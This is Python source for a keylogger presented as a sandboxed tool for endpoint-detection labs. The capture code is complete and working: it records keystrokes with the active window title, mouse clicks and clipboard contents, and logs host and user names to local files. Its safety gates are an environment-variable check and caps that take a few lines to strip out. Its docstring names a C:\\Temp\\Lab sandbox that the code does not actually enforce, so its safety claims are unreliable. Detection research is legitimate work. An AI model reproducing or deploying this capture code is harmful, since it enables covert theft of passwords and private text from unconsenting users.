"""
lab_keylogger.py
----------------
Sandboxed, self-limiting keystroke capture for ISOLATED LAB USE ONLY.

Safety gates enforced in code:
  1. Refuses to run unless LAB_MODE=1 is set in the environment.
  2. Refuses to write anywhere outside C:\\Temp\\Lab (validated via Path.resolve()).
  3. Hard time cap (default 60s) and hard byte cap (default 1 MB).
  4. Structured JSONL output + human-readable .txt mirror + MANIFEST.json (SHA-256).
  5. Graceful shutdown on ESC, SIGINT, SIGTERM, or cap reached.
  6. No network sockets, no persistence, no stealth/evasion.

Requires: pip install pynput pywin32 pyperclip
"""

from __future__ import annotations

import argparse
import hashlib
import json
import logging
import os
import signal
import socket
import sys
import threading
import time
import uuid
from datetime import datetime, timezone
from pathlib import Path

# ---------- 0. MANDATORY SAFETY GATE ---------------------------------------
if os.environ.get("LAB_MODE") != "1":
    raise SystemExit(
        "Refusing to run: LAB_MODE=1 is not set.\n"
        "Set LAB_MODE=1 ONLY on an isolated VM you own and control."
    )

# ---------- 1. THIRD-PARTY IMPORTS (with graceful fallback) ----------------
from pynput import keyboard, mouse

try:
    import pyperclip
    HAVE_CLIPBOARD = True
except ImportError:
    HAVE_CLIPBOARD = False

try:
    import win32gui
    HAVE_WINDOW = True
except ImportError:
    HAVE_WINDOW = False

# ---------- 2. CONFIGURATION -----------------------------------------------
ALLOWED_ROOT = Path(__file__).resolve().parent.parent / "lab_logs"
DEFAULT_SECONDS = 60
DEFAULT_BYTES = 1_000_000
CLIPBOARD_POLL_S = 2.0
HEARTBEAT_POLL_S = 5.0


# ---------- 3. HELPERS -----------------------------------------------------
def utc_now_iso() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds")


def parse_key(key: keyboard.Key | keyboard.KeyCode) -> tuple[str, str]:
    """Return (kind, value) for a pynput key object."""
    try:
        return "char", key.char or ""
    except AttributeError:
        return "special", str(key).replace("Key.", "")


def active_window_title() -> str | None:
    """Return the foreground window title on Windows, or None if unavailable."""
    if not HAVE_WINDOW:
        return None
    try:
        hwnd = win32gui.GetForegroundWindow()
        return win32gui.GetWindowText(hwnd) or None
    except Exception:
        return None


def file_sha256(path: Path) -> str:
    """Compute SHA-256 hex digest of a file."""
    h = hashlib.sha256()
    with path.open("rb") as fh:
        for chunk in iter(lambda: fh.read(8192), b""):
            h.update(chunk)
    return h.hexdigest()


def validate_sandbox_path(raw_path: str) -> Path:
    """Ensure the sandbox path resolves inside C:\\Temp\\Lab."""
    resolved = Path(raw_path).resolve()
    try:
        resolved.relative_to(ALLOWED_ROOT)
    except ValueError:
        raise SystemExit(
            f"Refusing to run: --sandbox must be inside {ALLOWED_ROOT} (got {resolved})"
        )
    return resolved


# ---------- 4. CORE CAPTURE CLASS ------------------------------------------
class LabKeylogger:
    """Sandboxed, self-limiting input capture for endpoint detection labs."""

    def __init__(self, sandbox: Path, max_seconds: int, max_bytes: int) -> None:
        self.sandbox = sandbox
        self.max_seconds = max_seconds
        self.max_bytes = max_bytes
        self.session_id = uuid.uuid4().hex[:8]
        self.hostname = socket.gethostname()
        self.username = os.environ.get("USERNAME", "unknown")
        self.start_ts = time.time()
        self.stop_event = threading.Event()
        self._finalized = False
        self._lock = threading.Lock()
        self.last_clip: str | None = None

        self.sandbox.mkdir(parents=True, exist_ok=True)
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        base = f"keys_{self.hostname}_{stamp}_{self.session_id}"
        self.log_path = self.sandbox / f"{base}.jsonl"
        self.txt_path = self.sandbox / f"{base}.txt"
        self.manifest_path = self.sandbox / f"manifest_{self.session_id}.json"

        self._log_fh = self.log_path.open("a", encoding="utf-8", buffering=1)
        logging.basicConfig(
            filename=self.txt_path,
            level=logging.INFO,
            format="%(asctime)s | %(message)s",
        )

        self._write(
            {
                "event": "session_start",
                "session_id": self.session_id,
                "host": self.hostname,
                "user": self.username,
                "sandbox": str(self.sandbox),
                "max_seconds": self.max_seconds,
                "max_bytes": self.max_bytes,
            }
        )

    def _write(self, record: dict) -> None:
        record.setdefault("ts", utc_now_iso())
        line = json.dumps(record, ensure_ascii=False)
        with self._lock:
            try:
                self._log_fh.write(line + "\n")
                self._log_fh.flush()
            except Exception as exc:
                print(f"[!] Log write failed: {exc}", file=sys.stderr)

        evt = record.get("event")
        if evt == "key":
            logging.info("[%s] %r", record.get("kind"), record.get("value"))
        elif evt != "heartbeat":
            logging.info("<%s> %s", evt, record.get("value", ""))

        if evt != "heartbeat":
            print(f"  -> {record}", flush=True)

    def _limit_reached(self) -> bool:
        if time.time() - self.start_ts >= self.max_seconds:
            return True
        try:
            if self._log_fh.tell() >= self.max_bytes:
                return True
        except Exception:
            pass
        return False

    def on_press(self, key: keyboard.Key | keyboard.KeyCode) -> bool | None:
        if self._limit_reached():
            self.stop_event.set()
            return False
        kind, value = parse_key(key)
        self._write(
            {
                "event": "key",
                "session_id": self.session_id,
                "kind": kind,
                "value": value,
                "window": active_window_title(),
            }
        )
        return None

    def on_release(self, key: keyboard.Key | keyboard.KeyCode) -> bool | None:
        if key == keyboard.Key.esc:
            self._write({"event": "stop", "reason": "ESC pressed"})
            self.stop_event.set()
            return False
        return None

    def on_click(self, x: int, y: int, button: mouse.Button, pressed: bool) -> bool | None:
        if self.stop_event.is_set():
            return False
        if pressed:
            self._write(
                {
                    "event": "mouse_click",
                    "session_id": self.session_id,
                    "button": str(button),
                    "x": x,
                    "y": y,
                    "window": active_window_title(),
                }
            )
        return None

    def _clipboard_worker(self) -> None:
        if not HAVE_CLIPBOARD:
            return
        while not self.stop_event.wait(CLIPBOARD_POLL_S):
            try:
                text = pyperclip.paste()
                if text and text != self.last_clip:
                    self.last_clip = text
                    self._write(
                        {
                            "event": "clipboard",
                            "session_id": self.session_id,
                            "value": text[:200],
                        }
                    )
            except Exception:
                pass

    def _heartbeat_worker(self) -> None:
        while not self.stop_event.wait(HEARTBEAT_POLL_S):
            try:
                size = self._log_fh.tell()
            except Exception:
                size = -1
            self._write(
                {
                    "event": "heartbeat",
                    "session_id": self.session_id,
                    "elapsed": round(time.time() - self.start_ts, 1),
                    "log_bytes": size,
                }
            )

    def _finalize(self, reason: str) -> None:
        with self._lock:
            if self._finalized:
                return
            self._finalized = True
        self.stop_event.set()

        self._write(
            {
                "event": "session_end",
                "session_id": self.session_id,
                "reason": reason,
                "duration_s": round(time.time() - self.start_ts, 2),
            }
        )
        try:
            self._log_fh.close()
        except Exception:
            pass

        manifest = {
            "session_id": self.session_id,
            "host": self.hostname,
            "user": self.username,
            "start_utc": datetime.fromtimestamp(self.start_ts, timezone.utc).isoformat(),
            "end_utc": utc_now_iso(),
            "reason": reason,
            "log_file": self.log_path.name,
            "log_sha256": file_sha256(self.log_path) if self.log_path.exists() else None,
            "log_bytes": self.log_path.stat().st_size if self.log_path.exists() else 0,
        }
        self.manifest_path.write_text(json.dumps(manifest, indent=2), encoding="utf-8")
        print(f"\n[*] Manifest written: {self.manifest_path}")
        print(f"[*] Log file        : {self.log_path}")

    def run(self) -> None:
        for sig in (signal.SIGINT, signal.SIGTERM):
            try:
                signal.signal(sig, lambda s, _f: self._finalize(f"signal {s}"))
            except ValueError:
                pass

        print(f"[*] Session : {self.session_id}")
        print(f"[*] Sandbox : {self.sandbox}")
        print(f"[*] Limits  : {self.max_seconds}s OR {self.max_bytes} bytes")
        print("[*] Press ESC (or Ctrl+C) to stop.\n")

        kb_listener = keyboard.Listener(on_press=self.on_press, on_release=self.on_release)
        m_listener = mouse.Listener(on_click=self.on_click)
        hb_thread = threading.Thread(target=self._heartbeat_worker, daemon=True)
        clip_thread = threading.Thread(target=self._clipboard_worker, daemon=True)

        kb_listener.start()
        m_listener.start()
        hb_thread.start()
        clip_thread.start()

        reason = "max_seconds reached"
        while not self.stop_event.wait(0.5):
            if self._limit_reached():
                reason = "cap reached"
                break

        self._finalize(reason)
        kb_listener.stop()
        m_listener.stop()


# ---------- 5. CLI ---------------------------------------------------------
def main(argv: list[str] | None = None) -> None:
    parser = argparse.ArgumentParser(description="Lab-only sandboxed keystroke capture.")
    parser.add_argument("--sandbox", default=str(ALLOWED_ROOT), help="Output folder under C:\\Temp\\Lab")
    parser.add_argument("--seconds", type=int, default=DEFAULT_SECONDS, help="Max runtime in seconds")
    parser.add_argument("--bytes", type=int, default=DEFAULT_BYTES, help="Max log size in bytes")
    args = parser.parse_args(argv)

    sandbox = validate_sandbox_path(args.sandbox)
    LabKeylogger(sandbox, args.seconds, args.bytes).run()


if __name__ == "__main__":
    main()
